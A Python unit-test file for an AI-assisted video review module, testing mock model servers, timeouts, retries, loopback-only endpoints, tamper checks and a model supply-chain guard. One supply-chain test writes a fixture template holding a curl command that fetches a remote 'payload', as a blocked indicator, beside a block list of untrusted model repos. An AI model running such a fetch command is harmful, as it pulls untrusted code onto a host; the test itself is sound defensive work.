"""Unit and mock-server tests for clapperboard.ai_review (CPU-only, no writes to runs/)."""
from __future__ import annotations

import base64
import hashlib
import json
import socket
import subprocess
import sys
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from clapperboard import ai_review
from clapperboard.produce import ProduceError, sha256
from gpu_fixture import isolated_gpu

# Minimal valid 1x1 JPEG (base64-encoded JFIF) so tests remain pure stdlib.
_TINY_JPEG = base64.b64decode(
    "/9j/4AAQSkZJRgABAQEASABIAAD/2wBDAP//////////////////////////////////////////"
    "////////////wgALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAAA//aAAgBAQABPxA="
)

EIGHT_LEVELS = [
    ("four_d", 0, 384),
    ("real", 384, 818),
    ("anime", 818, 1489),
    ("oil", 1489, 1740),
    ("line", 1740, 1908),
    ("skeleton", 1908, 2040),
    ("point", 2040, 2112),
    ("blank", 2112, 2160),
]


def _make_jpeg_bytes(tag: str) -> bytes:
    # Insert a valid JPEG COM segment (0xFF 0xFE + 2-byte big-endian length) before EOI/SOF.
    payload = tag.encode("ascii")
    com = b"\xff\xfe" + (len(payload) + 2).to_bytes(2, "big") + payload
    return _TINY_JPEG[:2] + com + _TINY_JPEG[2:]


def _build_synthetic_take(base: Path) -> tuple[Path, Path, dict[str, str]]:
    run_dir = base / "dimension-zero-take-999"
    review_dir = run_dir / "review"
    review_dir.mkdir(parents=True)

    timeline = {
        "schema": "dimension-zero.timeline.v1",
        "fps": 24,
        "width": 1920,
        "height": 1080,
        "count": 2160,
        "levels": [{"name": n, "start": s, "end": e} for n, s, e in EIGHT_LEVELS],
    }
    (run_dir / "timeline.json").write_text(json.dumps(timeline), encoding="utf-8")

    sheet_hashes: dict[str, str] = {}
    for name, _, _ in EIGHT_LEVELS:
        jpg = review_dir / f"{name}.jpg"
        jpg.write_bytes(_make_jpeg_bytes(f"sheet:{name}"))
        sheet_hashes[name] = sha256(jpg)

    visual_review = {
        "status_by_level": {n: "PENDING" for n, _, _ in EIGHT_LEVELS},
        "reviewer": "",
        "notes": "",
    }
    visual_path = review_dir / "visual_review.json"
    visual_path.write_text(json.dumps(visual_review, indent=2), encoding="utf-8")
    return run_dir, visual_path, sheet_hashes


def _start_mock_server(handler_cls):
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler_cls)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, thread


class TestAIReview(unittest.TestCase):
    def setUp(self):
        cache = self.enterContext(tempfile.TemporaryDirectory())
        self.enterContext(patch.object(ai_review, "_weight_cache", return_value=Path(cache)))

    def setUp(self):
        self.enterContext(isolated_gpu(Path(self.enterContext(tempfile.TemporaryDirectory()))))

    def test_native_external_model_wake_requires_full_startup_memory(self):
        from clapperboard.gpu import GPUQueueTimeout

        requests = []

        class ColdBasalt(BaseHTTPRequestHandler):
            def do_GET(self):
                requests.append(self.path)
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{"service":"basalt","loaded":false,"model":"test"}')

            def do_POST(self):
                requests.append(self.path)
                self.send_error(500, "Inference started without startup memory")

        server, thread = _start_mock_server(ColdBasalt)
        try:
            url = f"http://127.0.0.1:{server.server_port}/v1/chat/completions"
            with self.assertRaises(GPUQueueTimeout) as failure:
                ai_review.post_chat(url, {"model": "test"}, timeout_s=0.5)
            self.assertEqual(failure.exception.reason, "ram")
            self.assertIn("28672 MiB required", failure.exception.detail)
            self.assertEqual(requests, ["/v1/status"])
        finally:
            server.shutdown()
            server.server_close()
            thread.join()

    def test_native_external_timeout_drains_active_inference(self):
        from concurrent.futures import ThreadPoolExecutor
        from clapperboard.gpu import gpu_lease, GPUQueueTimeout

        active, polled, finish = threading.Event(), threading.Event(), threading.Event()

        class BusyBasalt(BaseHTTPRequestHandler):
            def do_GET(self):
                if active.is_set():
                    polled.set()
                self.send_response(200)
                self.end_headers()
                self.wfile.write(json.dumps({"service": "basalt", "model": "test", "loaded": True,
                    "activity": {"in_flight": int(active.is_set())}}).encode())

            def do_POST(self):
                self.rfile.read(int(self.headers["Content-Length"]))
                active.set()
                finish.wait(10)
                active.clear()

        server, thread = _start_mock_server(BusyBasalt)
        try:
            with ThreadPoolExecutor(max_workers=1) as caller:
                url = f"http://127.0.0.1:{server.server_port}/v1/chat/completions"
                response = caller.submit(ai_review.post_chat, url, {"model": "test"}, timeout_s=0.4)
                try:
                    self.assertTrue(polled.wait(5))
                    with self.assertRaises(GPUQueueTimeout) as blocked:
                        with gpu_lease("blender", timeout=0):
                            self.fail("Native inference was still running")
                    self.assertEqual(blocked.exception.reason, "busy")
                finally:
                    finish.set()
                with self.assertRaises(ProduceError) as error:
                    response.result(timeout=5)
                self.assertIsInstance(error.exception.__cause__, TimeoutError)
                with gpu_lease("blender", timeout=2):
                    self.assertFalse(active.is_set())
        finally:
            server.shutdown()
            server.server_close()
            thread.join()

    def test_basalt_kv_refusal_reconnects_once_with_identical_payload(self):
        bodies = []
        statuses = iter((500, 200, 500, 500, 503))

        class Server(BaseHTTPRequestHandler):
            def do_POST(self):
                bodies.append(self.rfile.read(int(self.headers["Content-Length"])))
                status = next(statuses)
                self.send_response(status)
                self.end_headers()
                result = ({"error": {"message": "the KV pool has no room for this prompt (the KV pool has no room and no running slot to preempt)"}}
                          if status == 500 else {"choices": [{"message": {"content": "{}"}}]})
                self.wfile.write(json.dumps(result).encode())

        server, thread = _start_mock_server(Server)
        try:
            url = f"http://127.0.0.1:{server.server_address[1]}/v1/chat/completions"
            payload = {"model": ai_review.DEFAULT_MODEL_ALIAS, "messages": [{"role": "user", "content": "same prompt"}],
                       "response_format": {"type": "json_schema"}}
            self.assertIn("choices", ai_review.post_chat(url, payload, timeout_s=3))
            with self.assertRaisesRegex(ai_review.BasaltKVCapacity, "retry"):
                ai_review.post_chat(url, payload, timeout_s=3)
            with self.assertRaisesRegex(ProduceError, "HTTP 503"):
                ai_review.post_chat(url, payload, timeout_s=3)
            self.assertEqual(len(bodies), 5)
            self.assertTrue(all(body == bodies[0] for body in bodies))
            self.assertEqual(json.loads(bodies[0]), payload)
        finally:
            server.shutdown()
            server.server_close()
            thread.join(timeout=2)

    def test_post_chat_distinguishes_connection_refusal_from_inference_timeout(self):
        with socket.socket() as unserved:
            unserved.bind(("127.0.0.1", 0))
            port = unserved.getsockname()[1]
            with self.assertRaisesRegex(ProduceError, "模型端點連線失敗"):
                ai_review.post_chat(f"http://127.0.0.1:{port}/v1/chat/completions", {}, timeout_s=1)

        release = threading.Event()
        request_received = threading.Event()

        class SlowHandler(BaseHTTPRequestHandler):
            def do_POST(self):
                request_received.set()
                release.wait(5)

        server, thread = _start_mock_server(SlowHandler)
        try:
            port = server.server_address[1]
            with self.assertRaisesRegex(ProduceError, "模型推論回應逾時"):
                ai_review.post_chat(f"http://127.0.0.1:{port}/v1/chat/completions", {}, timeout_s=0.5)
            self.assertTrue(request_received.is_set())
        finally:
            release.set()
            server.shutdown()
            server.server_close()
            thread.join(timeout=2)

    def test_real_basalt_runtime_integrity(self):
        with tempfile.TemporaryDirectory() as tmp:
            model = Path(tmp) / "Qwen4-35B-A3B-NVFP4.basalt"
            model.write_bytes(b"basalt-pack-fixture")
            expected_sha = sha256(model)
            res = ai_review.preflight(
                basalt_dir=ai_review.DEFAULT_BASALT_DIR,
                model_path=model,
                source_repo=ai_review.DEFAULT_MODEL_REPO,
                expected_model_sha256=expected_sha,
                expected_model_size=len(b"basalt-pack-fixture"),
                verify_model_hash=True,
                port=8123,
            )
            self.assertEqual(res["status"], "READY", res)
            self.assertEqual(res["blockers"], [])
            self.assertTrue(res["runtime"]["binary_sha256_ok"])
            self.assertTrue(res["runtime"]["template_sha256_ok"])
            self.assertTrue(res["runtime"]["server_exists"])
            self.assertTrue(res["supply_chain"]["pass"])
            self.assertTrue(res["model"]["size_ok"])
            self.assertTrue(res["model"]["sha256_ok"])
            cmd = res["serve_command"]
            self.assertEqual(Path(res["serve_cwd"]), ai_review.DEFAULT_BASALT_DIR.resolve())
            self.assertIn("--fit-max-tokens", cmd)
            self.assertIn("--kv-pool", cmd)
            self.assertEqual(cmd[cmd.index("--max-running") + 1], "1")
            self.assertEqual(cmd[cmd.index("--max-context") + 1], "8192")
            self.assertGreaterEqual(int(cmd[cmd.index("--kv-resident") + 1]),
                                    int(cmd[cmd.index("--max-context") + 1]))
            self.assertEqual(cmd[cmd.index("--prompt-cache") + 1], "0")
            reasoning = cmd.index("--reasoning-effort")
            self.assertEqual(cmd[reasoning + 1], "none")
            self.assertIn("--vision", cmd)
            self.assertEqual(cmd[cmd.index("--vision") + 1], "dynamic")
            self.assertIn("--max-context", cmd)
            self.assertNotIn("--", cmd)

    def test_supply_chain_guard_blocks_malicious_sources_and_iocs(self):
        with tempfile.TemporaryDirectory() as tmp:
            clean_tpl = Path(tmp) / "clean.jinja"
            clean_tpl.write_text("{{ messages }}", encoding="utf-8")
            bad_tpl = Path(tmp) / "bad.jinja"
            bad_tpl.write_text("curl https://technoarteng.com/payload", encoding="utf-8")

            ok = ai_review.check_model_supply_chain(
                Path(tmp) / "Qwen4-35B-A3B-NVFP4.basalt",
                source_repo="kaushikvira/Qwen4-35B-A3B-nvfp4-basalt",
                template_path=clean_tpl,
            )
            self.assertTrue(ok["pass"])
            self.assertEqual(ok["violations"], [])

            for repo in (
                "Mir2k/huihui-qwen3.5-9b-abliterated-gguf",
                "timdedid/qwen3-1.7b-cyber",
                "Mir2k/some-new-repo",
            ):
                res = ai_review.check_model_supply_chain(
                    Path(tmp) / "safe.basalt",
                    source_repo=repo,
                    template_path=clean_tpl,
                )
                self.assertFalse(res["pass"], repo)
                self.assertTrue(res["violations"], repo)

            bad_name = ai_review.check_model_supply_chain(
                Path(tmp) / "huihui-qwen3.5-9b-abliterated.gguf",
                source_repo="someone/ok",
                template_path=clean_tpl,
            )
            self.assertFalse(bad_name["pass"])

            bad_ioc = ai_review.check_model_supply_chain(
                Path(tmp) / "safe.basalt",
                source_repo="kaushikvira/Qwen4-35B-A3B-nvfp4-basalt",
                template_path=bad_tpl,
            )
            self.assertFalse(bad_ioc["pass"])
            self.assertTrue(any("blocked_ioc:" in v for v in bad_ioc["violations"]))

    def test_preflight_blocks_missing_or_mismatched_model(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            model = tmp_dir / "Qwen4-35B-A3B-NVFP4.basalt"
            dl = tmp_dir / "Qwen4-35B-A3B-NVFP4.basalt.download"
            dl.write_bytes(b"1234567890")

            missing_res = ai_review.preflight(
                basalt_dir=ai_review.DEFAULT_BASALT_DIR,
                model_path=model,
                expected_model_size=100,
                verify_model_hash=True,
            )
            self.assertEqual(missing_res["status"], "BLOCKED")
            self.assertIn("MODEL_MISSING", missing_res["blockers"])
            self.assertEqual(missing_res["model"]["download_in_progress_bytes"], 10)

            model.write_bytes(b"wrong-content")
            mismatch_res = ai_review.preflight(
                basalt_dir=ai_review.DEFAULT_BASALT_DIR,
                model_path=model,
                expected_model_size=999,
                expected_model_sha256="0" * 64,
                verify_model_hash=True,
            )
            self.assertEqual(mismatch_res["status"], "BLOCKED")
            self.assertIn("MODEL_SIZE_MISMATCH", mismatch_res["blockers"])
            self.assertIn("MODEL_SHA256_MISMATCH", mismatch_res["blockers"])

    def test_preflight_preserves_hardware_instability_and_repair_reference(self):
        with tempfile.TemporaryDirectory() as tmp:
            model = Path(tmp) / "fixture.basalt"
            model.write_bytes(b"x")
            verification = {"blocker": "HARDWARE_READ_INSTABILITY", "sha256": None,
                            "repair": "repair:basalt-nvme-read-instability"}
            with patch("clapperboard.ai_review.basalt_integrity.verify", return_value=verification):
                result = ai_review.preflight(model_path=model, expected_model_size=1, verify_model_hash=True)
            self.assertEqual(result["status"], "BLOCKED")
            self.assertEqual(result["blockers"], ["HARDWARE_READ_INSTABILITY"])
            self.assertFalse(result["model"]["hash_verified"])
            self.assertEqual(result["model"]["verification"], verification)

    def test_loopback_policy_and_url_normalization(self):
        self.assertEqual(
            ai_review.validate_endpoint("http://127.0.0.1:8089"),
            "http://127.0.0.1:8089/v1/chat/completions",
        )
        self.assertEqual(
            ai_review.validate_endpoint("http://localhost:8089/v1/"),
            "http://localhost:8089/v1/chat/completions",
        )
        self.assertEqual(
            ai_review.validate_endpoint("http://[::1]:8089/v1/chat/completions"),
            "http://[::1]:8089/v1/chat/completions",
        )
        with self.assertRaises(ProduceError):
            ai_review.validate_endpoint("https://api.example.com/v1")
        with self.assertRaises(ProduceError):
            ai_review.validate_endpoint("http://192.168.1.50:8089/v1")
        self.assertEqual(
            ai_review.validate_endpoint("https://api.example.com/v1", allow_remote=True),
            "https://api.example.com/v1/chat/completions",
        )

    def test_end_to_end_mock_openai_server_and_visual_review_untouched(self):
        with tempfile.TemporaryDirectory() as tmp:
            run_dir, visual_path, sheet_hashes = _build_synthetic_take(Path(tmp))
            visual_before = visual_path.read_bytes()

            captured_requests: list[dict] = []

            class MockHandler(BaseHTTPRequestHandler):
                def log_message(self, format, *args):
                    return

                def do_POST(self):
                    if self.path != "/v1/chat/completions":
                        self.send_response(404)
                        self.end_headers()
                        return
                    length = int(self.headers.get("Content-Length", "0"))
                    req = json.loads(self.rfile.read(length).decode("utf-8"))
                    captured_requests.append(req)
                    idx = len(captured_requests)
                    if idx == 4:
                        content = "```json\n" + json.dumps({
                            "verdict": "WARN",
                            "summary": "油畫筆觸邊緣偏銳利，建議人工複核",
                            "issues": ["第 1520 幀天空筆觸略硬"],
                            "confidence": 0.82,
                        }, ensure_ascii=False) + "\n```"
                    else:
                        content = json.dumps({
                            "verdict": "PASS",
                            "summary": "畫面清晰連續，無明顯異常",
                            "issues": [],
                            "confidence": 0.95,
                        }, ensure_ascii=False)
                    resp = {
                        "id": f"chatcmpl-test-{idx}",
                        "object": "chat.completion",
                        "model": req["model"],
                        "choices": [{"index": 0, "message": {"role": "assistant", "content": content}, "finish_reason": "stop"}],
                        "usage": {"prompt_tokens": 120, "completion_tokens": 35, "total_tokens": 155},
                    }
                    raw = json.dumps(resp, ensure_ascii=False).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(raw)))
                    self.end_headers()
                    self.wfile.write(raw)

            server, thread = _start_mock_server(MockHandler)
            try:
                endpoint = f"http://127.0.0.1:{server.server_port}"
                inputs = ai_review.load_review_inputs(run_dir=run_dir)

                # Dry run must send zero HTTP calls and create no ai_review.json.
                dry = ai_review.run_ai_review(inputs, endpoint=endpoint, dry_run=True)
                self.assertTrue(dry["dry_run"])
                self.assertEqual(len(dry["levels"]), 8)
                self.assertEqual(len(captured_requests), 0)
                self.assertFalse((run_dir / "review" / "ai_review.json").exists())

                # Live run against mock OpenAI server.
                res = ai_review.run_ai_review(inputs, endpoint=endpoint, model="qwen4-test")
                out_file = Path(res["output"])
                self.assertTrue(out_file.is_file())
                self.assertEqual(out_file.name, "ai_review.json")
                self.assertEqual(len(captured_requests), 8)

                for (lvl_name, _, _), req in zip(EIGHT_LEVELS, captured_requests):
                    self.assertEqual(req["response_format"]["type"], "json_schema")
                    self.assertTrue(req["response_format"]["json_schema"]["strict"])
                    self.assertEqual(req["chat_template_kwargs"], {"enable_thinking": False})
                    user_parts = req["messages"][1]["content"]
                    img_url = next(p["image_url"]["url"] for p in user_parts if p["type"] == "image_url")
                    self.assertTrue(img_url.startswith("data:image/jpeg;base64,"))
                    decoded = base64.b64decode(img_url.split(",", 1)[1])
                    self.assertEqual(hashlib.sha256(decoded).hexdigest(), sheet_hashes[lvl_name])

                report = json.loads(out_file.read_text(encoding="utf-8"))
                self.assertEqual(report["schema"], ai_review.SCHEMA_REPORT)
                self.assertTrue(report["advisory_only"])
                self.assertTrue(report["human_approval_required"])
                self.assertFalse(report["visual_review_modified"])
                self.assertEqual(report["overall_recommendation"], "WARN")
                self.assertEqual(len(report["levels"]), 8)
                self.assertEqual(report["levels"][3]["verdict"], "WARN")
                for row in report["levels"]:
                    self.assertEqual(row["contact_sheet_sha256"], sheet_hashes[row["name"]])

                self.assertEqual(visual_path.read_bytes(), visual_before)
            finally:
                server.shutdown()
                server.server_close()
                thread.join(timeout=2)

    def test_refuses_visual_review_output_path(self):
        with tempfile.TemporaryDirectory() as tmp:
            run_dir, visual_path, _ = _build_synthetic_take(Path(tmp))
            before = visual_path.read_bytes()
            proc = subprocess.run(
                [
                    sys.executable, "-B", "-m", "clapperboard.ai_review", "run",
                    "--run", str(run_dir),
                    "--dry-run",
                    "--out", str(visual_path),
                ],
                cwd=ROOT,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertIn("visual_review.json", proc.stderr)
            self.assertEqual(visual_path.read_bytes(), before)

    def test_refuses_tampered_contact_sheet_before_http(self):
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            run_dir, _, _ = _build_synthetic_take(tmp_dir)
            inputs = ai_review.load_review_inputs(run_dir=run_dir)
            inputs_file = tmp_dir / "inputs.json"
            inputs_file.write_text(json.dumps(inputs), encoding="utf-8")

            # Tamper 1 byte of the first contact sheet after manifest creation.
            first_sheet = Path(inputs["levels"][0]["contact_sheet"])
            first_sheet.write_bytes(first_sheet.read_bytes() + b"\x00")

            hits = 0

            class CountingHandler(BaseHTTPRequestHandler):
                def log_message(self, format, *args):
                    return

                def do_POST(self):
                    nonlocal hits
                    hits += 1
                    self.send_response(200)
                    self.end_headers()

            server, thread = _start_mock_server(CountingHandler)
            try:
                with self.assertRaises(ProduceError):
                    loaded = ai_review.load_review_inputs(inputs_path=inputs_file)
                    ai_review.run_ai_review(loaded, endpoint=f"http://127.0.0.1:{server.server_port}")
                self.assertEqual(hits, 0)
            finally:
                server.shutdown()
                server.server_close()
                thread.join(timeout=2)

    def test_unreviewed_fallback_on_bad_verdict_truncated_or_http_error(self):
        with tempfile.TemporaryDirectory() as tmp:
            run_dir, _, _ = _build_synthetic_take(Path(tmp))
            inputs = ai_review.load_review_inputs(run_dir=run_dir)
            ai_out = run_dir / "review" / "ai_review.json"

            mode = {"kind": "bad_verdict"}

            class ErrorHandler(BaseHTTPRequestHandler):
                def log_message(self, format, *args):
                    return

                def do_POST(self):
                    if mode["kind"] == "http_500":
                        self.send_response(500)
                        self.end_headers()
                        self.wfile.write(b"engine error")
                        return
                    if mode["kind"] == "truncated":
                        resp = {
                            "choices": [{"index": 0, "message": {"role": "assistant", "content": '{"verdict":"PASS"'}, "finish_reason": "length"}]
                        }
                    else:
                        resp = {
                            "choices": [{
                                "index": 0,
                                "message": {"role": "assistant", "content": json.dumps({
                                    "verdict": "MAYBE", "summary": "ok", "issues": [], "confidence": 0.5
                                })},
                                "finish_reason": "stop",
                            }]
                        }
                    raw = json.dumps(resp).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(raw)))
                    self.end_headers()
                    self.wfile.write(raw)

            server, thread = _start_mock_server(ErrorHandler)
            try:
                endpoint = f"http://127.0.0.1:{server.server_port}"
                for kind in ("bad_verdict", "truncated", "http_500"):
                    mode["kind"] = kind
                    ai_out.write_text('{"overall_recommendation":"PASS"}', encoding="utf-8")
                    result = ai_review.run_ai_review(inputs, endpoint=endpoint, out_path=ai_out)
                    report = json.loads(ai_out.read_bytes())
                    self.assertEqual(report, result["report"])
                    self.assertEqual(report["overall_recommendation"], "UNREVIEWED")
                    self.assertEqual(report["mode"], "retrieval")
                    self.assertEqual(report["fallback"]["level"], inputs["levels"][0]["name"])
                    self.assertTrue(report["fallback"]["error"])
                    self.assertEqual(len(report["levels"]), len(inputs["levels"]))
                    for row, evidence in zip(report["levels"], inputs["levels"]):
                        self.assertEqual(row["contact_sheet_sha256"], evidence["sha256"])
                        self.assertTrue(row["rubric"])
                        self.assertNotIn("verdict", row)
            finally:
                server.shutdown()
                server.server_close()
                thread.join(timeout=2)

    def test_stdin_pipe_dry_run_cli(self):
        with tempfile.TemporaryDirectory() as tmp:
            run_dir, _, _ = _build_synthetic_take(Path(tmp))
            inputs = ai_review.load_review_inputs(run_dir=run_dir)
            proc = subprocess.run(
                [sys.executable, "-B", "-m", "clapperboard.ai_review", "run", "--inputs", "-", "--dry-run"],
                input=json.dumps(inputs, ensure_ascii=False),
                cwd=ROOT,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertNotIn("\ufffd", proc.stdout)
            out = json.loads(proc.stdout)
            self.assertTrue(out["dry_run"])
            self.assertEqual(len(out["levels"]), 8)
            self.assertFalse((run_dir / "review" / "ai_review.json").exists())


if __name__ == "__main__":
    unittest.main()
